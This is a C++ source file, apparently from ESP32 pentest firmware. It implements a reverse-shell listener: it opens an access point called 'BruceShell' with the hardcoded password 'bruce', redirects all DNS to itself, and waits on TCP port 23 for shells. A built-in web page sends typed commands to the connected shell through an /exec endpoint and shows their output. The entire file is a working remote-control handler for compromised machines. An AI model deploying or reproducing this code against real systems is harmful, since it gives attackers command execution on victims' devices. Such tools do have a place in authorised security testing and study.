#if !defined(LITE_VERSION)
#include "core/display.h"
#include "core/wifi/wifi_common.h"
#include <DNSServer.h>
#include <WebServer.h>
#include <WiFi.h>
#include <WiFiClient.h>

// 23.12.2026 (Weg C): WebSocket/AsyncWebServer -> synchroner WebServer + /exec.
// Der Shell-Client haengt per TCP an Port 23; das Web-Frontend schickte den Befehl
// bisher ueber ws://.../ws. WS wurde nur als Frage->Antwort genutzt (Befehl rein,
// <=3 s Ausgabe sammeln, 1x zurueck) -> ersetzt durch HTTP GET /exec?cmd=...
// Damit faellt der letzte AsyncTCP/ESPAsyncWebServer-Nutzer weg (Flash/RAM-Gewinn),
// gleiche WebServer-Klasse wie Evil Portal (S6) und WebUI (S7). NetworkServer::begin()
// setzt SO_REUSEADDR -> Port 80 nach stop() sofort wieder frei (kein ERR_USE/-8).

void ReverseShell() {
    WebServer webServer(80);
    DNSServer dnsServer;
    IPAddress apGateway(192, 168, 4, 1);
    WiFiServer tcpServer(23);
    WiFiClient tcpClient;
    bool shellConnected = false;

    // ── Setup ──────────────────────────────────────────────────
    tft.fillScreen(bruceConfig.bgColor);
    tft.setTextSize(FM);
    tft.setTextColor(TFT_RED, bruceConfig.bgColor);
    tft.drawCentreString("Reverse Shell", tftWidth / 2, 10, 1);
    tft.setTextColor(TFT_WHITE, bruceConfig.bgColor);
    tft.setTextSize(FP);
    tft.setCursor(15, 33);
    tft.println("Developed by Fourier & Ninja-jr");
    tft.println("Starting reverse shell server...");

    WiFi.mode(WIFI_AP);
    if (!WiFi.softAPConfig(apGateway, apGateway, IPAddress(255, 255, 255, 0))) {
        tft.println("Failed to configure AP");
        return;
    }

    // ── AP Password: bruce ─────────────────────────────────────
    if (!WiFi.softAP("BruceShell", "bruce")) {
        tft.println("Failed to start AP");
        return;
    }

    tft.println("Wi-Fi AP Started: BruceShell (pass: bruce)");
    tft.println("IP: " + apGateway.toString());

    tcpServer.begin();
    tft.println("TCP server started on port 23.");

    // ── Web Interface (synchron, /exec statt WebSocket) ─────────
    webServer.on("/", HTTP_GET, [&webServer]() {
        String html = R"rawliteral(
            <!DOCTYPE html>
            <html>
            <head>
                <title>BruceShell</title>
                <style>
                    body { background: #0a0a1a; color: #00ff41; font-family: 'Courier New', monospace; margin: 0; padding: 20px; }
                    .container { max-width: 800px; margin: auto; }
                    .status { display: inline-block; width: 12px; height: 12px; border-radius: 50%; }
                    .online { background: #00ff41; }
                    .offline { background: #ff0040; }
                    input { width: 70%; padding: 10px; background: #16213e; color: #00ff41; border: 1px solid #00ff41; }
                    button { padding: 10px 20px; background: #16213e; color: #00ff41; border: 1px solid #00ff41; cursor: pointer; }
                    button:hover { background: #1a2a4e; }
                    #output { background: #0a0a1a; padding: 10px; min-height: 300px; max-height: 400px; white-space: pre-wrap; border: 1px solid #00ff41; margin-top: 10px; overflow-y: auto; }
                    .footer { margin-top: 20px; font-size: 12px; color: #666; }
                </style>
            </head>
            <body>
                <div class="container">
                    <h1>🔴 BruceShell <span id="statusDot" class="status offline"></span> <span id="statusText">Idle</span></h1>
                    <p>IP: 192.168.4.1 | Port: 23</p>
                    <div style="display: flex; gap: 10px; flex-wrap: wrap;">
                        <input type="text" id="cmd" placeholder="Enter command..." onkeyup="if(event.keyCode==13) sendCommand();" autofocus>
                        <button onclick="sendCommand();">Execute</button>
                        <button onclick="clearOutput();">Clear</button>
                    </div>
                    <div id="output">~ BruceShell\n~ Connected: Waiting for shell...</div>
                    <div class="footer">Shell connects via TCP 192.168.4.1:23</div>
                </div>
                <script>
                    function setStatus(on) {
                        document.getElementById('statusDot').className = on ? 'status online' : 'status offline';
                        document.getElementById('statusText').innerText = on ? 'Online' : 'Offline';
                    }
                    function sendCommand() {
                        var cmd = document.getElementById('cmd').value;
                        if (!cmd) return;
                        document.getElementById('cmd').value = '';
                        document.getElementById('cmd').focus();
                        var out = document.getElementById('output');
                        fetch('/exec?cmd=' + encodeURIComponent(cmd)).then(function(r) {
                            setStatus(r.ok);
                            return r.text();
                        }).then(function(t) {
                            out.innerText += t;
                            out.scrollTop = out.scrollHeight;
                        }).catch(function() { setStatus(false); });
                    }
                    function clearOutput() {
                        document.getElementById('output').innerText = '';
                    }
                </script>
            </body>
            </html>
        )rawliteral";
        webServer.send(200, "text/html", html);
    });

    // Browser-Befehl: GET /exec?cmd=... -> an TCP-Shell weiter, <=3 s Ausgabe sammeln,
    // als Text zurueck. Laeuft synchron im handleClient()-Kontext (Haupt-Loop) -> kein
    // AsyncTCP-Handoff mehr. Nur Mini-Shell/kurze Ausgaben -> Blockieren <=3 s ist ok.
    webServer.on("/exec", HTTP_GET, [&webServer, &tcpClient, &shellConnected]() {
        String cmd = webServer.arg("cmd");
        cmd.trim();
        if (cmd.length() == 0) {
            webServer.send(400, "text/plain", "Empty command.\r\n");
            return;
        }
        if (!(shellConnected && tcpClient)) {
            webServer.send(503, "text/plain", "Error: No shell connected.\r\n");
            return;
        }
        tcpClient.println(cmd);
        String output = "";
        unsigned long timeout = millis() + 3000;
        while (millis() < timeout) {
            if (tcpClient.available()) { output += tcpClient.readString(); }
            if (output.endsWith("\n> ") || output.endsWith("\n$ ") || output.endsWith("\n# ")) { break; }
            if (check(EscPress)) { break; }
            delay(10);
        }
        if (output.length() == 0) output = "[Command executed, no output]\r\n";
        webServer.send(200, "text/plain", output);
    });

    webServer.begin();
    tft.println("Web server started on port 80!");
    tft.println("Open http://192.168.4.1/ in a browser");

    dnsServer.start(53, "*", apGateway);

    // ── Main Loop ──────────────────────────────────────────────
    while (true) {
        dnsServer.processNextRequest();
        webServer.handleClient(); // synchroner Server muss gepumpt werden

        if (!shellConnected) {
            tcpClient = tcpServer.accept();
            if (tcpClient) {
                tft.println("Client connected.");
                tcpClient.println("~Welcome to BruceShell.");
                tcpClient.println("~Developed by Fourier & Ninja-jr");
                tcpClient.println("~Type 'help' for available commands");
                shellConnected = true;
            }
        }

        if (shellConnected && !tcpClient.connected()) {
            tft.println("Client disconnected.");
            shellConnected = false;
            tcpClient.stop();
        }

        if (check(EscPress)) {
            tft.println("Exiting reverse shell server...");
            tcpClient.stop();
            tcpServer.stop();
            webServer.stop(); // Port 80 sofort frei (SO_REUSEADDR)
            dnsServer.stop();
            // Free the AP's RAM (otherwise BLE features fail with Low RAM later)
            wifiDisconnect();
            break;
        }
        delay(10);
    }
}
#endif
